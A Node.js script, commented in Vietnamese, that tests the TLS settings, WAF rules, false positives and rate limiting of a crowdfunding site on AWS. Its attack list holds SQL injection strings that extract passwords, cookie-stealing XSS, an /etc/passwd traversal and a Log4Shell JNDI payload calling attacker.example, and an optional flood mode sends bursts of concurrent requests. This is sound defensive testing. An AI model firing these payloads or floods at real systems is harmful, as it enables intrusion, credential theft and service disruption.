// Kiểm tra lớp biên của bản đang chạy trên AWS (TLS, tường lửa, chặn nhầm, giới hạn tần suất). Chỉ dùng với hệ thống
// của chính mình:
//   node infra/scripts/verify-aws.mjs https://gopmam.com [--flood]
// Trước khi sửa DNS: ALB_IP=<IP của ALB> để nối thẳng vào ALB mà vẫn dùng đúng tên miền (cần alb_extra_cidrs).
// --flood gửi dồn dập để xem giới hạn tần suất; IP của bạn sẽ bị chặn khoảng một phút.
// Mỗi yêu cầu tấn công chỉ mang chuỗi mẫu để xem tường lửa có nhận ra không; không khai thác gì.
import https from "node:https";
import { connect } from "node:tls";

const base = new URL(process.argv[2] ?? "https://gopmam.com");
const address = process.env.ALB_IP;
const lookup = address ? (_host, options, done) => (options.all ? done(null, [{ address, family: 4 }]) : done(null, address, 4)) : undefined;
const agent = new https.Agent({ keepAlive: true, maxSockets: 50 });
let failures = 0;

function report(ok, text) {
  if (!ok) failures += 1;
  console.log(`${ok ? "ĐẠT " : "LỖI "} ${text}`);
}

/** Dùng node:https thay fetch để giữ nguyên đường dẫn (fetch tự rút gọn "../"). */
function request(path, { method = "GET", headers = {}, json } = {}) {
  const body = json === undefined ? undefined : JSON.stringify(json);
  return new Promise((resolve, reject) => {
    const req = https.request(
      {
        agent,
        host: base.hostname,
        lookup,
        path,
        method,
        headers: {
          "User-Agent": "Mozilla/5.0 (kiem tra lop bien)",
          Accept: "*/*",
          // Vào thẳng ALB thì tự thêm header mà Cloudflare sẽ gửi (WAF đếm yêu cầu theo header này).
          ...(address ? { "CF-Connecting-IP": "203.0.113.9" } : {}),
          ...(body ? { "Content-Type": "application/json", "Content-Length": Buffer.byteLength(body) } : {}),
          ...headers,
        },
      },
      (res) => {
        const chunks = [];
        res.on("data", (chunk) => chunks.push(chunk));
        res.on("end", () => resolve({ status: res.statusCode, headers: res.headers, text: Buffer.concat(chunks).toString() }));
      },
    );
    req.on("error", reject);
    req.end(body);
  });
}

// Backend trả 401 cho yêu cầu chưa đăng nhập, nên 403 ở đây là do tường lửa (AWS WAF hoặc Cloudflare).
const blocked = (response) => response.status === 403;

console.log(`1. TLS (${address ? `thẳng vào ALB ${address}` : base.hostname})`);
const tls = (version) =>
  new Promise((resolve) => {
    // SECLEVEL=0: để máy khách chịu đề nghị TLS cũ, nhờ vậy việc từ chối (nếu có) là do máy chủ.
    const socket = connect({ host: address ?? base.hostname, port: 443, servername: base.hostname, minVersion: version, maxVersion: version, ciphers: "DEFAULT@SECLEVEL=0" });
    socket.once("secureConnect", () => {
      socket.destroy();
      resolve(true);
    });
    socket.once("error", () => resolve(false));
  });
for (const version of ["TLSv1.3", "TLSv1.2"]) report(await tls(version), `${version} được chấp nhận`);
for (const version of ["TLSv1.1", "TLSv1"]) report(!(await tls(version)), `${version} bị từ chối`);

console.log("2. Dịch vụ");
for (const path of ["/", "/api/health", "/api/v1/health", "/api/v1/campaigns?limit=1"]) {
  const response = await request(path);
  report(response.status === 200, `${path} → ${response.status}`);
}

console.log("3. Tường lửa chặn tấn công mẫu");
const attacks = [
  ["SQL injection (tham số)", "/api/v1/campaigns?search=" + encodeURIComponent("1' OR '1'='1' UNION SELECT password FROM users-- -")],
  ["XSS (tham số)", "/tim-kiem?q=" + encodeURIComponent("<script>alert(document.cookie)</script>")],
  ["Đọc file hệ thống", "/api/v1/campaigns?search=" + encodeURIComponent("../../../../etc/passwd")],
  ["Log4Shell (header)", "/", { headers: { "X-Api-Version": "${jndi:ldap://attacker.example/a}" } }],
  ["Dò quét (không có User-Agent)", "/", { headers: { "User-Agent": "" } }],
  ["SQL injection (JSON)", "/api/v1/auth/check-email", { method: "POST", json: { email: "a' UNION SELECT name, password_hash FROM users WHERE '1'='1" } }],
  ["XSS (JSON)", "/api/v1/comments", { method: "POST", json: { content: "<script>alert(document.cookie)</script>" } }],
];
for (const [name, path, options] of attacks) {
  const response = await request(path, options);
  report(blocked(response), `${name} → ${response.status}`);
}

console.log("4. Nội dung hợp lệ không bị chặn nhầm");
const story =
  "<h2>Vì sao chúng tôi cần bạn?</h2><p>Điểm trường Phiêng Cà có 42 em; mùa mưa, mái tôn dột &amp; lớp học phải nghỉ. " +
  '"Cháu muốn đi học" – em Páo nói.</p><ul><li>Mái tôn: 25.000.000&nbsp;₫ (50%)</li><li>Công thợ: 10 triệu</li></ul>' +
  '<p><img src="/api/v1/media/anh.webp" alt="Lớp học"> Xem thêm tại <a href="https://example.org/truong?a=1&b=2">đây</a>.</p>';
const ipn = { notification_type: "ORDER_PAID", order: { order_status: "CAPTURED", order_amount: "10000", order_invoice_number: "GMKIEMTRA1", order_description: "Ung ho Gop Mam" } };
const legitimate = [
  ["IPN SePay không có User-Agent (khóa sai)", "/api/v1/payments/sepay/ipn", { method: "POST", json: ipn, headers: { "User-Agent": "", "X-Secret-Key": "khoa-sai" } }],
  ["Mật khẩu có ký tự đặc biệt", "/api/v1/auth/login", { method: "POST", json: { email: "nguoidung@example.com", password: "' OR 1=1;-- <Gop>Mam#2026" } }],
  ["Câu chuyện dự án HTML", "/api/v1/campaigns", { method: "POST", json: { title: "Thay mái lớp học bản Phiêng Cà", description: story, goalAmount: 60000000 } }],
  ["Câu chuyện dài 40 KB", "/api/v1/campaigns", { method: "POST", json: { title: "Dài", description: story.repeat(70), goalAmount: 60000000 } }],
  ["Bài cập nhật HTML", "/api/v1/campaigns/abc/posts", { method: "POST", json: { title: "Tuần 1", content: story } }],
  ["Bình luận tiếng Việt", "/api/v1/comments", { method: "POST", json: { content: "Chúc dự án thành công! Mình ủng hộ 200k; nhờ nhóm cập nhật & gửi hóa đơn nhé :) <3" } }],
  ["Tìm kiếm có dấu", "/api/v1/campaigns?search=" + encodeURIComponent("trẻ em vùng cao & học bổng 50%")],
  ["Sửa hồ sơ bằng PATCH", "/api/v1/users/abc", { method: "PATCH", json: { name: "Nguyễn Thị Ánh Tuyết", phone: "0901234567" } }],
  ["Trở về từ SePay", "/du-an/abc/ung-ho?donation=384c66dd-41e6-4316-a544-b4141682595c&payment=success", { headers: { Referer: "https://pay.sepay.vn/" } }],
];
for (const [name, path, options] of legitimate) {
  const response = await request(path, options);
  report(!blocked(response) && response.status !== 429, `${name} → ${response.status}`);
}

if (process.argv.includes("--flood")) {
  console.log("5. Giới hạn tần suất (WAF đếm theo cửa sổ 60 giây, cập nhật chậm vài chục giây)");
  const counts = {};
  const started = Date.now();
  let firstBlock = null;
  while (Date.now() - started < 90_000) {
    const batch = await Promise.all(Array.from({ length: 50 }, () => request("/api/v1/health").catch(() => ({ status: "lỗi" }))));
    for (const { status } of batch) {
      counts[status] = (counts[status] ?? 0) + 1;
      if (status === 429 && firstBlock === null) firstBlock = Math.round((Date.now() - started) / 1000);
    }
    await new Promise((resolve) => setTimeout(resolve, 250));
  }
  console.log(`     ${JSON.stringify(counts)}; bắt đầu chặn sau ${firstBlock ?? "—"} giây`);
  report(firstBlock !== null, "gửi dồn dập từ một IP bị chặn 429");
}

agent.destroy();
console.log(failures === 0 ? "\nTất cả đều đạt." : `\n${failures} mục không đạt.`);
process.exitCode = failures === 0 ? 0 : 1;
